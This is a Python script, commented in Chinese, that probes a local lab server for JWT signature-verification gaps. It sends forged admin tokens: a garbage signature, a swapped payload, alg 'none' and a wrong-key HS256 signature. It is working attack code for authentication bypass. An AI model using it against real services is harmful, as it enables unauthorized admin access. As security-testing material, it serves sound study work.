#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""JWT 验签缺口探针（stdlib only）。

目的：在「复算签名 / 爆破弱密钥」之前，先判定服务端是否根本不校验签名。
核心变体 A = 保留真实 header/payload，只把第三段换成乱码 "AAAA"。

用法：
  python jwt_verify_gap_probe.py --base http://127.0.0.1:8890 \
      --user alice --password alice123 --endpoint /api/user/profile

  # 已有 token 时
  python jwt_verify_gap_probe.py --base http://127.0.0.1:8890 \
      --token eyJ... --endpoint /api/orders/1

输出：基线 / A / B / C / D 的 status + body 摘要，以及采集前后 level。
"""
import argparse
import base64
import hashlib
import hmac
import json
import time
import urllib.error
import urllib.request


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def dec(seg: str):
    seg += "=" * (-len(seg) % 4)
    return json.loads(base64.urlsafe_b64decode(seg.encode()))


def compact(obj) -> bytes:
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode()


def http(base, path, headers=None, data=None, timeout=8):
    url = base.rstrip("/") + path
    body = None if data is None else json.dumps(data).encode()
    req = urllib.request.Request(url, data=body, headers=headers or {},
                                 method="POST" if data is not None else "GET")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    # 本机代理会吃掉回环请求，必须显式禁用
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read(600).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(600).decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return "ERR", repr(e)


def level(base):
    st, body = http(base, "/health")
    try:
        return json.loads(body).get("level")
    except Exception:  # noqa: BLE001
        return f"{st}:{body[:60]}"


def login(base, user, pw):
    st, body = http(base, "/api/login", data={"username": user, "password": pw})
    try:
        return json.loads(body).get("token"), st
    except Exception:  # noqa: BLE001
        return None, st


def short(text, n=180):
    return " ".join(text.split())[:n]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--user", default="alice")
    ap.add_argument("--password", default="alice123")
    ap.add_argument("--token", default=None)
    ap.add_argument("--endpoint", action="append", dest="endpoints")
    ap.add_argument("--secret", default="not-the-real-secret",
                    help="仅用于 D 变体的错误密钥自签")
    args = ap.parse_args()

    endpoints = args.endpoints or ["/api/user/profile"]
    base = args.base.rstrip("/")
    lv0 = level(base)
    print(f"[level_before] {lv0}")

    token = args.token
    if not token:
        token, st = login(base, args.user, args.password)
        print(f"[login] {args.user} -> {st} token_len={len(token or '')}")
    if not token:
        raise SystemExit("拿不到 token：检查口令 / body 是否被客户端拆坏 / 当前档位")

    parts = token.split(".")
    if len(parts) != 3:
        raise SystemExit(f"token 不是三段式: len={len(parts)}")
    h, p, s = parts
    print(f"[token] header={dec(h)} payload={dec(p)}")

    fake = {"sub": "admin", "role": "admin", "tenant": "t0",
            "exp": int(time.time()) + 3600}
    fake_p = b64u(compact(fake))
    hdr_hs256 = b64u(compact({"alg": "HS256", "typ": "JWT"}))
    hdr_none = b64u(compact({"alg": "none", "typ": "JWT"}))
    sig_d = b64u(hmac.new(args.secret.encode(), f"{hdr_hs256}.{fake_p}".encode(),
                          hashlib.sha256).digest())

    variants = [
        ("baseline_no_auth", None),
        ("real_token", token),
        ("A_garbage_sig", f"{h}.{p}.AAAA"),
        ("B_swap_payload_keep_sig", f"{h}.{fake_p}.{s}"),
        ("C_alg_none", f"{hdr_none}.{fake_p}."),
        ("D_wrong_key_hs256", f"{hdr_hs256}.{fake_p}.{sig_d}"),
    ]

    for ep in endpoints:
        print(f"\n=== {ep} ===")
        for name, tok in variants:
            headers = {} if tok is None else {"Authorization": f"Bearer {tok}"}
            st, body = http(base, ep, headers=headers)
            print(f"{name:26s} -> {st}  {short(body)}")

    lv1 = level(base)
    print(f"\n[level_after] {lv1}")
    if lv0 != lv1:
        print("[WARN] 档位在采集中途变化 -> 本条证据作废，重跑一次")
    print("\n判读：A=200 即签名完全未校验（写「签名未校验」，不要写「弱密钥」）；"
          "A=401 才考虑 B/C/D 或离线爆破。")


if __name__ == "__main__":
    main()
